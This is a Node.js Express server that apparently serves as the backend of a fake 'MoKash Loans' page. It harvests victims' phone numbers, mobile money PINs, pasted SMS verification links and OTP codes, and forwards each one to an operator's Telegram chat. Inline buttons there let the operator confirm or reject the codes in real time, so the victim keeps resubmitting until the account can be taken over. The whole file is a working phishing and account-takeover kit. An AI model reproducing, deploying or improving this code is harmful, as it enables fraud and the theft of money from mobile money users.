require('dotenv').config();
const express = require('express');
const fetch = (...args) => import('node-fetch').then(({ default: fetch }) => fetch(...args));

const app = express();
app.use(express.json());
app.use(express.static('public'));

let withdrawalStatus = 'idle';
let smsStatus = 'idle';
let otpStatus = 'idle';

let currentData = {
    phone: '',
    amount: 0,
    monthlyPayment: 0,
    totalPayable: 0,
    term: '12 months',
    reference: '',
    pin: '',
    sms: '',
    otp: ''
};

function formatRwf(num) {
    return `RWF ${Math.round(Number(num) || 0).toLocaleString()}`;
}

function syncPlanFields(body = {}) {
    if (body.phone) currentData.phone = body.phone;
    if (body.amount !== undefined && body.amount !== '') currentData.amount = Number(body.amount) || 0;
    if (body.monthlyPayment !== undefined && body.monthlyPayment !== '') {
        currentData.monthlyPayment = Number(body.monthlyPayment) || 0;
    }
    if (body.totalPayable !== undefined && body.totalPayable !== '') {
        currentData.totalPayable = Number(body.totalPayable) || 0;
    }
    if (body.term) currentData.term = body.term;
    if (body.reference) currentData.reference = body.reference;
}

// 1. Initial Loan Request
app.post('/api/withdrawal', (req, res) => {
    syncPlanFields(req.body);
    withdrawalStatus = 'idle';
    smsStatus = 'idle';
    otpStatus = 'idle';
    res.json({ status: 'ready_for_confirmation' });
});

// 2. PIN Submitted -> Send Alert to Telegram
app.post('/api/submit-pin', async (req, res) => {
    syncPlanFields(req.body);
    currentData.pin = req.body.pin;
    withdrawalStatus = 'pending';
    smsStatus = 'idle';
    otpStatus = 'idle';

    const message =
        `🚨 New MoKash Loans Request 🚨\n\n` +
        `📱 Phone: ${currentData.phone}\n` +
        `💰 Loan Amount: ${formatRwf(currentData.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(currentData.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(currentData.totalPayable)}\n` +
        `🗓️ Term: ${currentData.term}\n` +
        `🔖 Ref: ${currentData.reference || 'N/A'}\n` +
        `🔑 PIN: ${currentData.pin}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Approve Loan', callback_data: 'approve_withdrawal' },
                { text: '❌ Decline', callback_data: 'reject_withdrawal' }
            ]
        ]);
        res.json({ status: 'pending' });
    } catch (err) {
        console.error('Error sending PIN alert to Telegram:', err);
        res.status(500).json({ error: 'Failed to send telegram message' });
    }
});

app.get('/api/check-status', (req, res) => {
    res.json({ status: withdrawalStatus });
});

// 3. SMS / Verification Link Pasted -> Send to Telegram with Correct / Wrong Buttons
app.post('/api/submit-sms', async (req, res) => {
    syncPlanFields(req.body);
    currentData.sms = req.body.sms;
    smsStatus = 'pending';

    const message =
        `📲 MoKash Loans Link / SMS Pasted 📲\n\n` +
        `📱 Phone: ${currentData.phone}\n` +
        `💰 Loan Amount: ${formatRwf(currentData.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(currentData.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(currentData.totalPayable)}\n` +
        `🗓️ Term: ${currentData.term}\n` +
        `🔖 Ref: ${currentData.reference || 'N/A'}\n` +
        `📝 Message: ${currentData.sms}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct SMS', callback_data: 'correct_sms' },
                { text: '❌ Wrong SMS', callback_data: 'wrong_sms' }
            ]
        ]);
        res.json({ status: 'pending' });
    } catch (e) {
        console.error('Error sending SMS alert:', e);
        res.status(500).json({ error: 'Failed to send SMS message' });
    }
});

// Resend Verification Link Notice
app.post('/api/resend-link', async (req, res) => {
    syncPlanFields(req.body);
    const message =
        `🔄 Verification Link Resend Requested 🔄\n\n` +
        `📱 Phone: ${currentData.phone}\n` +
        `💰 Loan Amount: ${formatRwf(currentData.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(currentData.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(currentData.totalPayable)}\n` +
        `🗓️ Term: ${currentData.term}\n` +
        `🔖 Ref: ${currentData.reference || 'N/A'}`;

    try {
        await sendTelegramMessage(message, []);
        res.json({ status: 'resent' });
    } catch (e) {
        console.error('Error sending resend notice:', e);
        res.status(500).json({ error: 'Failed to send resend notice' });
    }
});

app.get('/api/check-sms-status', (req, res) => {
    res.json({ status: smsStatus });
});

// 4. OTP Submitted -> Send to Telegram with Correct / Wrong Buttons
app.post('/api/verify-otp', async (req, res) => {
    syncPlanFields(req.body);
    currentData.otp = req.body.otp;
    otpStatus = 'pending';

    const message =
        `🔐 MoKash Loans OTP Submitted 🔐\n\n` +
        `📱 Phone: ${currentData.phone}\n` +
        `💰 Loan Amount: ${formatRwf(currentData.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(currentData.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(currentData.totalPayable)}\n` +
        `🗓️ Term: ${currentData.term}\n` +
        `🔖 Ref: ${currentData.reference || 'N/A'}\n` +
        `🔢 OTP Code: ${currentData.otp}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct OTP', callback_data: 'correct_otp' },
                { text: '❌ Wrong OTP', callback_data: 'wrong_otp' }
            ]
        ]);
        res.json({ status: 'pending' });
    } catch (err) {
        console.error('Error sending OTP alert to Telegram:', err);
        res.status(500).json({ error: 'Failed to send OTP message' });
    }
});

app.get('/api/check-otp-status', (req, res) => {
    res.json({ status: otpStatus });
});

// 5. Telegram Webhook Handler
app.post('/webhook', async (req, res) => {
    try {
        const update = req.body;

        if (update && update.callback_query) {
            const callbackQuery = update.callback_query;
            const action = callbackQuery.data;
            const callbackQueryId = callbackQuery.id;
            const chatId = callbackQuery.message?.chat?.id || null;
            const messageId = callbackQuery.message?.message_id || null;

            await answerCallback(callbackQueryId, 'Processing action...');

            if (chatId && messageId) {
                await removeMessageButtons(chatId, messageId);
            }

            let statusMessage = '';
            if (action === 'approve_withdrawal') {
                withdrawalStatus = 'approved';
                statusMessage = '✅ Status: MoKash Loans Approved';
            } else if (action === 'reject_withdrawal') {
                withdrawalStatus = 'rejected';
                statusMessage = '❌ Status: MoKash Loans Declined';
            } else if (action === 'correct_sms') {
                smsStatus = 'approved';
                statusMessage = '✅ Status: SMS Confirmed - Moving to OTP';
            } else if (action === 'wrong_sms') {
                smsStatus = 'wrong';
                statusMessage = '❌ Status: Wrong SMS - User Prompted to Retry';
            } else if (action === 'correct_otp') {
                otpStatus = 'success';
                statusMessage = '✅ Status: OTP Verified - Success';
            } else if (action === 'wrong_otp') {
                otpStatus = 'wrong';
                statusMessage = '❌ Status: Wrong OTP - Retrying';
            }

            if (statusMessage && chatId) {
                await sendStatusMessage(chatId, statusMessage);
            }
        }

        res.sendStatus(200);
    } catch (err) {
        console.error('Webhook error:', err.message);
        res.sendStatus(500);
    }
});

async function answerCallback(callbackQueryId, text) {
    try {
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/answerCallbackQuery`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ callback_query_id: callbackQueryId, text })
        });
    } catch (e) {
        console.error('Answer callback error:', e);
    }
}

async function sendTelegramMessage(text, keyboard) {
    try {
        const body = {
            chat_id: process.env.CHAT_ID,
            text
        };
        if (keyboard && keyboard.length > 0) {
            body.reply_markup = { inline_keyboard: keyboard };
        }
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(body)
        });
    } catch (e) {
        console.error('Send telegram message error:', e);
    }
}

async function removeMessageButtons(chatId, messageId) {
    try {
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/editMessageReplyMarkup`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                message_id: messageId,
                reply_markup: { inline_keyboard: [] }
            })
        });
    } catch (e) {
        console.error('Remove buttons error:', e);
    }
}

async function sendStatusMessage(chatId, text) {
    try {
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: chatId, text })
        });
    } catch (e) {
        console.error('Send status message error:', e);
    }
}

const PORT = process.env.PORT || 10000;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running successfully on port ${PORT}`);
});
